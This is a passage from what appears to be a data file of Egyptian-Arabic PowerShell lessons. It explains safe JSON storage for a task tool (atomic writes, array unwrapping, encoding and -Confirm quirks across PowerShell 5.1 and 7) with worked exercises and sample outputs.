    + FullyQualifiedErrorId : GenericMeasurePropertyNotFound,Microsoft.PowerShell.Commands.MeasureObjectCommand
~~~` },
            { lvl: 'تحدي', t: R`شغّل [[Write-Store]] و [[Read-Store]] في 5.1 على قايمة فيها مهمتين بالعربي، وبص على الملف.`, done: R`الملف فيه [[value]] و [[Count]] بدل array، فـ [[Read-Store]] بيرجّع حاجة غلط. بعد ما تكتبها [[ConvertTo-Json -InputObject $Tasks -Depth 5]] الملف بقى array في النسختين، بس [[@(Read-Store).Count]] في 5.1 لسه ١. وبعد ما تكتب القراية [[return @(($raw | ConvertFrom-Json))]] بيطبع ٢ في 7 و 5.1، والعربي مقري صح.`, sol: R`~~~powershell
# Read-Store و Write-Store زي الدرس بالظبط
$StorePath = Join-Path $PWD 'store\tasks.json'
$list = @(
    [pscustomobject]@{ id = 1; text = 'اكتب التقرير'; done = $false },
    [pscustomobject]@{ id = 2; text = 'اشتري لبن'; done = $true }
)
Write-Store -Tasks $list
Get-Content $StorePath -Encoding utf8
$back = @(Read-Store)
"Count = $($back.Count)  أول عنصر فيه: $($back[0].PSObject.Properties.Name -join ', ')"
~~~

~~~text الناتج (PowerShell 5.1، كود الدرس)
{
    "value":  [
                  {
                      "id":  1,
                      "text":  "اكتب التقرير",
                      "done":  false
                  },
                  {
                      "id":  2,
                      "text":  "اشتري لبن",
                      "done":  true
                  }
              ],
    "Count":  2
}
Count = 1  أول عنصر فيه: value, Count
~~~

الملف بقى object فيه [[value]] و [[Count]]، و [[Read-Store]] رجّع حاجة واحدة خصايصها [[value]] و [[Count]] بدل مهمتين. وده اللي بيخلي [[Measure-Object -Property id]] يقع بعدين.

**أول تصليح: [[-InputObject]] في [[Write-Store]].**

~~~powershell
ConvertTo-Json -InputObject $Tasks -Depth 5 | Set-Content -Path $tmp -Encoding utf8 -WhatIf:$false -Confirm:$false
~~~

~~~text الناتج (PowerShell 5.1، بعد -InputObject بس)
[
    {
        "id":  1,
        "text":  "اكتب التقرير",
        "done":  false
    },
    {
        "id":  2,
        "text":  "اشتري لبن",
        "done":  true
    }
]
Count = 1  أول نص = اكتب التقرير اشتري لبن
~~~

**الملف اتصلح، بس القراية لسه غلط.** [[Count = 1]] والنص الأول طلع النصين لازقين في بعض. السبب إن [[ConvertFrom-Json]] في 5.1 بيطلّع الـ JSON array كله **كحاجة واحدة** في الـ pipeline، فـ [[@( )]] بتعمل قايمة فيها عنصر واحد هو القايمة كلها.

**التصليح التاني: قوسين جوه [[@( )]] في [[Read-Store]].**

~~~powershell
return @(($raw | ConvertFrom-Json))
~~~

القوسين الجوّانيين بيخلّصوا الـ pipeline ويحطّوا ناتجه كقيمة، وقيمة هي array أصلًا، فـ [[@( )]] بتسيبها زي ما هي بدل ما تلفّها. في 7 [[ConvertFrom-Json]] بيفرد العناصر أصلًا، فالقوسين مبيغيّروش حاجة هناك.

~~~text الناتج (بالتصليحين، PowerShell 7.7 و 5.1 نفس الناتج)
Count = 2  النصوص: اكتب التقرير | اشتري لبن
مهمة واحدة: Count = 1
ولا مهمة: الملف = []  Count = 0
~~~

جرّبنا كمان مهمة واحدة وصفر مهام، لأن دول الحالتين اللي بيكسروا الكود عادة. والعربي مقري صح في الاتنين لأن الكتابة والقراية الاتنين [[-Encoding utf8]].

**الخلاصة:** 5.1 محتاج تصليحين مش واحد: [[-InputObject]] في الكتابة، و [[@(( ))]] في القراية. والتصليحين شغالين في 7 من غير أي فرق.` },
          ],
          sol: R`~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
PS> @(1) | ConvertTo-Json
1

PS> , @(1) | ConvertTo-Json
[
  1
]
~~~

**من غير الفاصلة** الـ pipeline بيفرد القايمة لعنصر واحد، و [[ConvertTo-Json]] بيشوف رقم فبيكتب [[1]].

**بالفاصلة** الفاصلة بتعمل array جواها القايمة، فالـ pipeline بيفرد الطبقة البرّانية بس ويوصّل القايمة كما هي، فالناتج [[[1]]].

**ليه ده مهم في أداتنا؟** لو عندك مهمة واحدة والملف اتكتب [[{ "id": 1, ... }]] بدل [[[ { "id": 1, ... } ]]]، لما تقراه تاني هتلاقي object مش قايمة، و [[.Count]] هتدّي حاجة غريبة. الفاصلة بتخلي الملف شكله ثابت دايمًا.

**وفي 5.1** نفس السطر التاني طلّع حاجة تانية خالص:

~~~text الناتج (PowerShell 5.1، اتشغّل فعلًا)
PS> , @(1) | ConvertTo-Json
{
    "value":  [
                  1
              ],
    "Count":  1
}
~~~

عشان كده في 5.1 الشكل الصح [[ConvertTo-Json -InputObject @(1)]]، وده بيطلّع [[[ 1 ]]] في النسختين (التمرين الأول).`,
          deep: {
            why: R`الأداة دي معاها بيانات اليوزر. أداة بتفقد بياناتك مرة واحدة مش هيستخدمها تاني. الكتابة الذرية سطرين زيادة بيمنعوا ده.`,
            how: R`**الكتابة الذرية (atomic write):**

~~~text
الطريقة الخطر                     الطريقة الصح
───────────────                   ─────────────
افتح الملف الأصلي                 اكتب في file.tmp
امسح محتواه       ← لو وقعت هنا   خلّص الكتابة
اكتب الجديد          البيانات راحت  انقل file.tmp فوق الأصلي  ← لحظي
~~~

[[Move-Item -Force]] على نفس القرص بيعدّل جدول الملفات بس، فاحتمال إنك تقع في نصه شبه معدوم. ولو وقعت قبل النقل، الملف الأصلي لسه سليم والمؤقت هو اللي ضاع.

**[[Read-Store]] وحالاته التلاتة:**

| الحالة | الرد |
|---|---|
| الملف مش موجود | [[@()]] — أول تشغيل، مش خطأ |
| الملف فاضي | [[@()]] — بيحصل لو اتقطعت كتابة قديمة |
| الملف بايظ | [[throw]] برسالة فيها المسار |

[[[string]::IsNullOrWhiteSpace($raw)]] بتمسك الفاضي والمسافات مع بعض.

**ليه [[throw]] مش [[return @()]]** للملف البايظ؟ لأن إرجاع قايمة فاضية معناها «مفيش مهام»، وأول [[add]] هتكتب فوق البيانات البايظة وتضيّعها خالص. الأحسن توقف وتقول لليوزر.

**[[ConvertTo-Json -Depth]]:** الافتراضي ٢. أي object جوه object جوه object بيتحوّل لنص [[System.Object[]]] بدل محتواه. حط [[-Depth 5]] أو أكتر وانت مرتاح.

**[[-Encoding utf8]]:** في PowerShell 7 الافتراضي UTF-8 من غير BOM، وفي 5.1 [[Set-Content]] بيكتب بصفحة كود الويندوز (ANSI) و [[Out-File]] بيكتب UTF-16. فاكتبها صراحة عشان الملف يتقرا صح في النسختين.

**[[-StorePath]] كـ parameter:** دي فكرة اسمها dependency injection. الأداة مش بتعرف مكان الملف من ثابت، بتاخده من بره مع قيمة افتراضية معقولة. النتيجة: الاختبارات بتدّيها ملف مؤقت.`,
            when: "أي أداة بتكتب ملف بيانات لليوزر.",
            mistakes: R`تكتب فوق الملف الأصلي على طول.

وتنسى الفاصلة قبل [[$Tasks]] فالملف يبقى شكله مختلف لما يكون فيه عنصر واحد.

وتسيب [[-Depth]] الافتراضي فتلاقي [[System.Object[]]] مكتوبة في الـ JSON.

وتحط مسار الملف ثابت جوه الكود، فتبقى مش قادر تختبر من غير ما تلعب في بياناتك.`
          },
          teach: R`## الفكرة

أول أداة بتخزّن بيانات. الجزء الصعب مش الكتابة، الجزء الصعب إنك **متخسرش** البيانات.

الناتج اللي تحت من تشغيل حقيقي على ويندوز 11 / PowerShell 7.7.

> **الكود في الوحدة دي مكتوب لـ PowerShell 7.** في 5.1 الأداة بتقع من تاني [[add]] بسبب فرقين في [[ConvertTo-Json]] و [[ConvertFrom-Json]]. سايبينهم عن قصد: تالت تمرين هنا بيوريك الفرقين ويصلّحهم، وتالت تمرين في «اختبر أداتك» بيخلي الأداة واختباراتها تعدّي في النسختين.

---

## ١. الواجهة

~~~text شكل الاستخدام
.\task.ps1 add "اكتب التقرير" -Tag work -Due 2026-11-05
.\task.ps1 list -Tag work -Open
.\task.ps1 done -Id 3
.\task.ps1 rm -Id 3
.\task.ps1 stats
~~~

نفس فكرة المشروع الأول: فعل في الأول، وبعده التفاصيل. و [[add]] بياخد النص في الموقع التاني عشان [[add "كلام"]] تشتغل من غير [[-Text]].

**والملف:** [[$env:LOCALAPPDATA\task-tool\tasks.json]]، وهو **parameter** مش ثابت:

~~~powershell
[string]$StorePath = "$env:LOCALAPPDATA\task-tool\tasks.json"
~~~

ده هيبقى مهم جدًا في خطوة الاختبارات.

---

## ٢. [[Read-Store]]: تلات حالات

~~~powershell
function Read-Store {
    if (-not (Test-Path $StorePath)) { return @() }
    try {
        $raw = Get-Content $StorePath -Raw -Encoding utf8
        if ([string]::IsNullOrWhiteSpace($raw)) { return @() }
        return @($raw | ConvertFrom-Json)
    } catch {
        throw "ملف المهام تالف: $StorePath"
    }
}
~~~

| السطر | الحالة | الرد | ليه |
|---|---|---|---|
| [[Test-Path]] | الملف مش موجود | [[@()]] | أول تشغيل، ده طبيعي |
| [[IsNullOrWhiteSpace]] | الملف فاضي | [[@()]] | ممكن تكون كتابة قديمة اتقطعت |
| [[catch]] | الـ JSON بايظ | [[throw]] | **مينفعش** نكمّل |

### ليه [[throw]] في الحالة التالتة؟

لو رجّعنا [[@()]] (قايمة فاضية) لملف بايظ، الأداة هتفتكر إن مفيش مهام، وأول [[add]] هتكتب فوق الملف و **تضيّع كل حاجة كانت فيه**.

الوقوف بصوت عالي أحسن. اليوزر يقدر يفتح الملف ويصلحه.

### [[@( )]] حوالين [[ConvertFrom-Json]]

~~~powershell
return @($raw | ConvertFrom-Json)
~~~

عشان لو الملف فيه مهمة واحدة، الناتج يفضل **قايمة** مش object واحد.

> وبرضه فيه فخ تاني هنا اكتشفناه بالتجربة، وهنشوفه في الخطوة الجاية.

### وفي 5.1: [[@( )]] لوحدها مش كفاية

جرّبنا [[Read-Store]] دي في 5.1 على ملف فيه مهمتين مكتوب array سليم:

~~~text الناتج (PowerShell 5.1، اتشغّل فعلًا)
Count = 1  أول نص = اكتب التقرير اشتري لبن
~~~

5.1 بيطلّع الـ JSON array كله **كحاجة واحدة** من [[ConvertFrom-Json]]، فـ [[@( )]] عملت قايمة فيها عنصر واحد هو القايمة كلها، و [[.text]] بتاعه لزق النصين. الحل قوسين زيادة:

~~~powershell
return @(($raw | ConvertFrom-Json))
~~~

القوسين الجوّانيين بيخلّصوا الـ pipeline ويرجّعوا الـ array كقيمة، و [[@( )]] على array بتسيبه زي ما هو. في 7 مبيغيّروش حاجة، فالشكل ده شغال في النسختين.

---

## ٣. [[Write-Store]]: اكتب من غير ما تخسر

~~~powershell
function Write-Store {
    param([array]$Tasks)
    $dir = Split-Path -Parent $StorePath
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force -WhatIf:$false -Confirm:$false | Out-Null }
    $tmp = "$StorePath.tmp"
    , $Tasks | ConvertTo-Json -Depth 5 | Set-Content -Path $tmp -Encoding utf8 -WhatIf:$false -Confirm:$false
    Move-Item -Path $tmp -Destination $StorePath -Force -WhatIf:$false -Confirm:$false
}
~~~

### الكتابة الذرية

~~~text
الطريقة الخطر                          الطريقة الصح
──────────────────                     ──────────────────
١. افتح tasks.json                     ١. اكتب في tasks.json.tmp
٢. امسح محتواه     ← الكهربا تقطع هنا  ٢. خلّص الكتابة
٣. اكتب الجديد        = كل حاجة راحت   ٣. انقل .tmp فوق الأصلي  ← لحظي
~~~

[[Move-Item -Force]] على نفس القرص بيغيّر مدخل الملف في جدول النظام بس. فإما الملف القديم كامل، أو الجديد كامل. مفيش حالة نُص.

### الفاصلة اللي قبل [[$Tasks]]

~~~powershell
, $Tasks | ConvertTo-Json -Depth 5
~~~

**دي مش غلطة مطبعية.** نجرّب الفرق:

~~~powershell
@(1) | ConvertTo-Json
~~~

~~~text الناتج (اتشغّل فعلًا)
1
~~~

~~~powershell
, @(1) | ConvertTo-Json
~~~

~~~text الناتج (اتشغّل فعلًا)
[
  1
]
~~~

### ليه؟

الـ pipeline في PowerShell **بيفرد القوايم**. لما تبعت [[@(1)]] في الـ pipe، اللي بيوصل للي بعده هو الرقم [[1]] مش القايمة.

[[,]] قبل أي حاجة بتعمل **array جواها الحاجة دي**. فاللي بيدخل الـ pipe بقى [[@( @(1) )]]، والـ pipeline بيفرد الطبقة البرّانية بس، فالقايمة بتوصل كاملة.

### وده بيفرق فعلًا

| عدد المهام | من غير الفاصلة | بالفاصلة |
|---|---|---|
| ٠ | ولا حرف (ملف فاضي) | [[[]]] |
| ١ | [[{...}]] object | [[[{...}]]] قايمة |
| ٣ | [[[...]]] قايمة | [[[...]]] قايمة |

من غير الفاصلة، شكل الملف **بيتغيّر** حسب عدد المهام. وده بيكسر القراية.

### [[-Depth 5]]

[[ConvertTo-Json]] افتراضيًا بينزل **مستويين** بس. أي حاجة أعمق بتتكتب كنص زي [[System.Object[]]].

مهامنا بسيطة، بس [[-Depth 5]] تأمين رخيص.

### [[-Encoding utf8]]

| النسخة | [[Set-Content]] من غير [[-Encoding]] | [[Out-File]] و [[>]] |
|---|---|---|
| PowerShell 7 | UTF-8 من غير BOM | UTF-8 من غير BOM |
| PowerShell 5.1 | صفحة الكود بتاعة الويندوز (ANSI) | UTF-16 (Unicode) |

جرّبناها في 5.1 بكلمة [[مهمة]] وبصّينا على أول بايتات: [[Out-File]] طلع [[FF FE]] (علامة UTF-16)، و [[-Encoding utf8]] طلع [[EF BB BF]] (UTF-8 بـ BOM). و [[Set-Content]] من غيرها كتب بصفحة الكود الافتراضية للجهاز؛ على جهاز المعمل ده طلع بايتات UTF-8 لأن خيار «Use Unicode UTF-8 for worldwide language support» متفعّل عليه، لكن على أغلب الأجهزة الصفحة 1252 أو 1256، والعربي بيتكتب غلط أو بيتحوّل [[?]].

فلو سبتها، الملف اللي اتكتب في نسخة ممكن ميتقراش صح في التانية أو على جهاز تاني. اكتبها صراحة في الاتنين.

### و [[-WhatIf:$false]] و [[-Confirm:$false]] تاني

نفس درس المشروع الأول: [[New-Item]] و [[Set-Content]] و [[Move-Item]] بيرثوا [[-WhatIf]] و [[-Confirm]] من السكربت. إحنا عايزين [[-WhatIf]] يمنع **إضافة مهمة**، مش يمنع إنشاء الفولدر.

> بس خد بالك: [[Write-Store]] نفسها مش بتتنادى أصلًا لما [[ShouldProcess]] ترجّع [[False]]، فالـ [[-WhatIf:$false]] هنا احتياط لو ناديتها من مكان تاني.

### [[-Confirm:$false]] مش احتياط: من غيرها السؤال بيتكرر

[[-Confirm]] غير [[-WhatIf]]: لما اليوزر يوافق، [[Write-Store]] **بتتنادى**، والأوامر اللي جواها بتورث [[-Confirm]] فبتسأل هي كمان. جرّبنا أول نسخة (من غير [[-Confirm:$false]]) بـ [[rm -Id 3 -Confirm]]، وجاوبنا [[Y]] على أول سؤال و [[N]] على التاني:

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا، من غير -Confirm:$false)
Confirm
Are you sure you want to perform this action?
Performing the operation "remove" on target "#3 راجع الـ PR".
&Yes  Yes to &All  &No  No to A&ll  &Suspend
Y
Confirm
Are you sure you want to perform this action?
Performing the operation "Set Content" on target "Path: C:\Users\student\lab\AppData\Local\task-tool\tasks.json.tmp".
&Yes  Yes to &All  &No  No to A&ll  &Suspend
N
Move-Item: C:\Users\student\lab\task.ps1:37
Line |
  37 |      Move-Item -Path $tmp -Destination $StorePath -Force -WhatIf:$fals …
     |      ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
     | Cannot find path
     | 'C:\Users\student\lab\AppData\Local\task-tool\tasks.json.tmp' because it does not exist.
~~~

(الناتج ده من transcript، فالاختيارات ظاهرة [[&Yes  Yes to &All ...]]؛ في الترمنال بتشوفها [[[Y] Yes  [A] Yes to All ...]].)

سؤال تاني عن ملف [[.tmp]] اليوزر ميعرفش عنه حاجة. ولما قال [[N]]، المؤقت متكتبش و [[Move-Item]] وقع. **الملف الأصلي فضل سليم** (الكتابة الذرية حمته)، بس الأداة طلّعت error أحمر لعملية اليوزر وافق عليها.

بعد ما ضفنا [[-Confirm:$false]] على الأوامر التلاتة، نفس الأمر:

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
Confirm
Are you sure you want to perform this action?
Performing the operation "remove" on target "#3 راجع الـ PR".
&Yes  Yes to &All  &No  No to A&ll  &Suspend
Y

id      : 3
text    : راجع الـ PR
tag     : work
due     : 
done    : False
created : 12/23/2026 9:19:36 PM
~~~

سؤال واحد عن المهمة نفسها، وبعده المهمة اللي اتمسحت. القرار بيتاخد مرة واحدة عند [[ShouldProcess]]، وكل اللي جوه بينفّذ.

---

## ٤. ليه [[-StorePath]] parameter؟

~~~powershell
[string]$StorePath = "$env:LOCALAPPDATA\task-tool\tasks.json"
~~~

الطريقة السهلة كانت:

~~~powershell
$StorePath = "$env:LOCALAPPDATA\task-tool\tasks.json"   # ثابت جوه الكود
~~~

الفرق بيبان في الخطوة الأخيرة:

~~~powershell
.\task.ps1 add 'test' -StorePath "$env:TEMP\test-123.json"
~~~

كده الاختبارات بتشتغل على ملف مؤقت، **ومهامك الحقيقية مش بتتلمس**. ومن غير الـ parameter، كل اختبار كان هيلعب في بياناتك.

القاعدة: **أي مسار أو إعداد خارجي، خليه parameter بقيمة افتراضية معقولة.**

---

## الخلاصة

- الأداة اللي بتخزّن بيانات لازم تفكّر في «الجهاز وقع في النص».
- الكتابة الذرية: ملف [[.tmp]] وبعدين [[Move-Item -Force]].
- [[Read-Store]] ليها تلات حالات، والملف البايظ لازم **يوقف** مش يرجّع فاضي.
- [[,]] قبل القايمة في الـ pipeline بتمنع فردها، فشكل الـ JSON يفضل ثابت.
- [[-Depth]] الافتراضي ٢ وبيضيّع البيانات العميقة.
- [[-Encoding utf8]] صراحة، لأن 5.1 افتراضيه مش UTF-8 ([[Set-Content]] بصفحة كود الجهاز، و [[Out-File]] UTF-16).
- مسار التخزين **parameter** مش ثابت — ده اللي بيخلي الاختبار ممكن.`,
          lines: [
            R`الدالة الوحيدة اللي بتقرا ملف المهام. أي جزء في الأداة عايز البيانات بيناديها، فلو غيّرت مكان التخزين أو شكله بعدين بتعدّل هنا بس.`,
            R`أول تشغيل مفيش ملف لسه، وده مش خطأ: مفيش مهام وخلاص. [[return @()]] بترجّع قايمة فاضية، بس اللي مناديها بيستلم [[$null]] فعلًا لأن الـ pipeline بيفرد القايمة الفاضية لولا حاجة (ده فخ الخطوة الجاية).`,
            R`بنبدأ [[try]] لأن الملف ممكن يكون موجود بس بايظ (الجهاز اتقفل وهو بيكتب، أو حد عدّله بإيده). الـ JSON البايظ بيرمي error بيوقف، والكتلة دي بتوديه للـ [[catch]] بدل ما يطلع لليوزر رسالة تحويل مش مفهومة.`,
            R`[[-Raw]] بتجيب الملف كله نص واحد بدل قايمة سطور، فنقدر نفحص في السطر الجاي إنه فاضي. و [[-Encoding utf8]] عشان نصوص المهام العربي تتقري صح، خصوصًا في 5.1 اللي افتراضيها للملفات من غير BOM مش UTF-8.`,
            R`ملف موجود بس فاضي أو فيه مسافات بس: برضه قايمة فاضية. [[Get-Content -Raw]] على ملف فاضي بيرجّع [[$null]]، و [[IsNullOrWhiteSpace]] بتمسك ده والنص الفاضي والمسافات. من غير السطر ده [[$null | ConvertFrom-Json]] بيطلّع error أحمر [[Cannot bind argument to parameter 'InputObject' because it is null]].`,
            R`بيحوّل النص لـ objects، و 7 بيطلّع عناصر الـ JSON array واحد واحد فـ [[@( )]] بتجمعهم في قايمة. بس الـ [[return]] بيفرد القايمة وهي خارجة، فاللي مناديها لازم يلفّها [[@( )]] تاني (الخطوة الجاية). في 5.1 ده مش كفاية: [[ConvertFrom-Json]] هناك بيطلّع الـ array كله كحاجة واحدة، فـ [[@( )]] بتعمل قايمة فيها عنصر واحد هو القايمة كلها (جرّبناها: [[Count = 1]] لملف فيه مهمتين)، والحل هناك [[@(($raw | ConvertFrom-Json))]] بقوسين زيادة.`,
            R`أي error في القراية أو التحويل بيوصل هنا، والغالب إن الـ JSON بايظ.`,
            R`بنوقف برسالة فيها مسار الملف عشان اليوزر يروح يصلّحه أو ياخد نسخة منه. أوعى ترجّع [[@()]] هنا: أول [[add]] بعدها هتكتب قايمة فيها مهمة واحدة فوق الملف، وكل المهام القديمة هتضيع في صمت.`,
            R`قفلة [[try/catch]].`,
            R`قفلة [[Read-Store]].`,
            R`الدالة الوحيدة اللي بتكتب في ملف المهام. بتكتب القايمة كلها كل مرة بدل ما تعدّل سطر جوه الملف، لأن JSON مينفعش تعدّل حتة من نصه بأمان.`,
            R`بتاخد القايمة في [[$Tasks]]. نوع [[array]] بيحوّل اللي يتبعت لقايمة: object واحد بيبقى قايمة فيها عنصر، و [[$null]] بيفضل [[$null]].`,
            R`بيجيب الفولدر اللي الملف هيتحط فيه، بإنه يشيل اسم الملف من آخر المسار.`,
            R`أول مرة الفولدر مش موجود، فبنعمله، و [[-Force]] بتعمل أي فولدر ناقص في السكة. [[-WhatIf:$false]] و [[-Confirm:$false]] عشان الكتابة متتعطلش ولا تسأل تاني لو [[-WhatIf]] أو [[-Confirm]] اتورّثوا لجوه؛ قرار نكتب ولا لأ اتاخد في بوابة [[ShouldProcess]] قبل ما ننادي الدالة أصلًا. و [[Out-Null]] بترمي الـ object اللي [[New-Item]] بيرجّعه.`,
            R`اسم ملف مؤقت جنب الأصلي زي [[tasks.json.tmp]]. بنكتب فيه الأول، فلو الكتابة وقعت في النص الأصلي يفضل سليم. وجنبه في نفس الفولدر عشان النقل بعدين يبقى تغيير اسم على نفس القرص مش نسخ.`,
            R`الفاصلة قبل [[$Tasks]] بتلف القايمة في قايمة تانية، فالـ pipeline بيفك الغلاف بس ويبعت القايمة لـ [[ConvertTo-Json]] كحاجة واحدة، فيطلع JSON array حتى لو فيها عنصر واحد أو صفر. [[-Depth 5]] لأن الافتراضي 2 بيقص الـ objects المتداخلة. ده سلوك PowerShell 7: في 5.1 نفس السطر بيكتب object فيه [[value]] و [[Count]] بدل array، وهناك الصح [[ConvertTo-Json -InputObject $Tasks]]، ومعاه تصليح القراية اللي في [[Read-Store]] (التمرين التالت بيجرّب الاتنين). و [[-Confirm:$false]] هنا وفي السطر الجاي لنفس سبب [[-WhatIf:$false]]: لو اليوزر كتب [[-Confirm]]، السؤال اتسأل مرة عند [[ShouldProcess]]، ومن غيرها [[Set-Content]] و [[Move-Item]] بيسألوا تاني.`,
            R`بعد ما الكتابة في المؤقت خلصت بنجاح بس، بننقله فوق الأصلي. [[-Force]] لازمة لأن الأصلي موجود، ومن غيرها [[Move-Item]] بيرفض بـ [[Cannot create a file when that file already exists]]. النقل على نفس القرص تغيير اسم، فالملف يا إما القديم كامل يا إما الجديد كامل، ومفيش لحظة يبقى فيها نص مكتوب.`,
            R`قفلة [[Write-Store]].`
          ]
        },

        {
          cmd: "مشروع ٢ — add وفخ المصفوفة",
          pre: ["ps/مشروع ٢ — التصميم والتخزين", "ps/array و hashtable", "ps/Measure-Object"],
          ref: [
            { t: "Microsoft Learn: about_Arrays", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_arrays" },
            { t: "Microsoft Learn: about_Pipelines", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pipelines" },
            { t: "Microsoft Learn: about_PSCustomObject", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pscustomobject" },
            { t: "Microsoft Learn: about_Operators", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_operators" },
          ],
          title: "تضيف عنصر لقايمة، والقايمة بتختفي",
          learn: R`تضيف عنصر لقايمة، وتقع في الفخ اللي بيقع فيه الكل وتفهم ليه.`,
          out: R`الإضافة شغالة حتى لما القايمة فيها عنصر واحد.`,
          use: {
            prog: R`دالة PowerShell **بتفرد** القايمة اللي فيها عنصر واحد وهي بترجّعها، فـ [[$tasks + $task]] بترمي [[does not contain a method named op_Addition]]. الحل [[@($tasks) + $task]] عند الاستخدام.`,
            cs: R`النوع اللي راجع من دالة مش دايمًا اللي كاتبها قصده. ده مصدر باگات في أي لغة فيها تحويل ضمني.`,
          },
          desc: R`الخطوة دي بتضيف مهمة. والكود الأول اللي كتبناه **وقع فعلًا**، والخطأ اللي طلع من النوع اللي بيضيّع وقت لو مش عارفه:

[[Method invocation failed because [System.Management.Automation.PSObject] does not contain a method named 'op_Addition']]

السبب: **الدالة في PowerShell بتفرد القايمة اللي فيها عنصر واحد وهي بترجّعها.** [[Read-Store]] كتبنا فيها [[return @(...)]]، ومع ده لما كان فيه مهمة واحدة الراجع كان **object** مش قايمة. و [[$object + $task]] ملهاش معنى.

الحل: [[@($tasks) + $task]] — لفّ القايمة في [[@( )]] **عند الاستخدام**، مش عند الإرجاع بس.

وباقي الخطوة:
[[[pscustomobject]@{ ... }]] بتعمل object بخصائص انت محددها، وده أحسن من hashtable لأن ترتيب الأعمدة بيتحفظ والعرض بيبقى جدول.
[[Measure-Object -Property id -Maximum]] بتجيب أكبر id عشان الجديد يبقى بعده.
[[(Get-Date).ToString('o')]] لوقت الإنشاء بصيغة ثابتة.`,
          example: R`function New-Id {
    param([array]$Tasks)
    if ($Tasks.Count -eq 0) { return 1 }
    return ([int]($Tasks | Measure-Object -Property id -Maximum).Maximum) + 1
}

function Add-Task {
    if ([string]::IsNullOrWhiteSpace($Text)) { throw 'محتاج نص المهمة: .\task.ps1 add "اعمل كذا"' }
    $tasks = Read-Store
    $task = [pscustomobject]@{
        id      = New-Id -Tasks $tasks
        text    = $Text
        tag     = if ($Tag) { $Tag } else { 'general' }
        due     = if ($DueSet) { $Due.ToString('yyyy-MM-dd') } else { $null }
        done    = $false
        created = (Get-Date).ToString('o')
    }
    if (-not $PSCmdlet.ShouldProcess("#$($task.id) $($task.text)", 'add')) { return }
    Write-Store -Tasks (@($tasks) + $task)
    $task
}`,
          flag: "script",
          try: R`جرّب الفخ بنفسك: اعمل دالة بترجّع [[@( 'a' )]] (قايمة فيها عنصر واحد)، وخزّن ناتجها في متغير، واطبع [[.GetType().Name]] بتاعه. هيطلع [[Object[]]] ولا [[String]]؟`,
          practice: [
            { lvl: 'سريع', t: R`[[$a = [pscustomobject]@{ id = 1 }; $a + [pscustomobject]@{ id = 2 }]]، وبعدين [[(@($a) + [pscustomobject]@{ id = 2 }).Count]].`, done: R`الأول بيطلّع نفس error الدرس: [[does not contain a method named 'op_Addition']]. والتاني بيطبع ٢، لأن [[@( )]] خلت الشمال قايمة.`, sol: R`~~~powershell
$a = [pscustomobject]@{ id = 1 }; $a + [pscustomobject]@{ id = 2 }
(@($a) + [pscustomobject]@{ id = 2 }).Count
~~~

~~~text الناتج (PowerShell 7.7)
InvalidOperation: C:\Users\student\scripts\b0.ps1:1
Line |
   1 |  $a = [pscustomobject]@{ id = 1 }; $a + [pscustomobject]@{ id = 2 }
     |                                    ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
     | Method invocation failed because [System.Management.Automation.PSObject] does not contain a method named
     | 'op_Addition'.
2
~~~

~~~text الناتج (PowerShell 5.1)
Method invocation failed because [System.Management.Automation.PSObject] does not contain a method named 'op_Addition'.
At C:\Users\student\scripts\b0.ps1:1 char:35
+ $a = [pscustomobject]@{ id = 1 }; $a + [pscustomobject]@{ id = 2 }
+                                   ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : InvalidOperation: (op_Addition:String) [], RuntimeException
    + FullyQualifiedErrorId : MethodNotFound

2
~~~

**ليه الأول وقع؟** [[+]] بيشتغل حسب النوع اللي على **الشمال**. الشمال هنا object واحد، والـ object ملوش عملية جمع، فـ PowerShell دوّر على [[op_Addition]] (الاسم الداخلي لـ [[+]]) وملقاهاش.

**ليه التاني اشتغل؟** [[@($a)]] حوّلت الشمال لقايمة فيها عنصر واحد، و [[+]] على قايمة معناها «قايمة جديدة فيها عناصر الاتنين»، فطلع ٢. ده بالظبط سطر [[Write-Store -Tasks (@($tasks) + $task)]] في الأداة.` },
            { lvl: 'تطبيق', t: R`غيّر [[return @('a')]] في دالة الدرس لـ [[return , @('a')]] واطبع [[.GetType().Name]] للناتج.`, done: R`بقى بيطبع Object[] بدل [[String]]: الفاصلة لفّت القايمة في قايمة، فالفرد شال الغلاف البرّاني بس. وتقدر تقول ليه الدرس اختار [[@( )]] عند اللي بينادي (بيشتغل حتى لو الدالة اتكتبت غلط).`, sol: R`~~~powershell
function Get-One { return @('a') }
(Get-One).GetType().Name

function Get-OneComma { return , @('a') }
(Get-OneComma).GetType().Name
(Get-OneComma).Count

function Get-None { return @() }
$n = Get-None; "Get-None بدون @(): " + ($null -eq $n)
"بـ @(): Count = " + @(Get-None).Count
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج)
String
Object[]
1
Get-None بدون @(): True
بـ @(): Count = 0
~~~

**[[return @('a')]]** الـ pipeline فرد القايمة وهي خارجة من الدالة، فوصل النص لوحده ([[String]]).

**[[return , @('a')]]** الفاصلة لفّت القايمة في قايمة تانية. الفرد شال الغلاف البرّاني بس، فوصلت القايمة نفسها ([[Object[]]] فيها عنصر واحد).

**طب ليه الدرس اختار [[@( )]] عند اللي بينادي؟** لأنها بتشتغل مهما الدالة رجّعت: لو رجّعت [[$null]] أو عنصر أو قايمة، [[@( )]] بتديك قايمة. والفاصلة لازم تفتكرها في **كل** [[return]] جوه الدالة؛ لو نسيتها في واحدة (زي [[return @()]] في أول [[Read-Store]]) الفخ بيرجع. وآخر سطرين بيوروا ده: [[Get-None]] من غير [[@( )]] رجّعت [[$null]]، وبيها بقت قايمة فاضية عددها صفر.` },
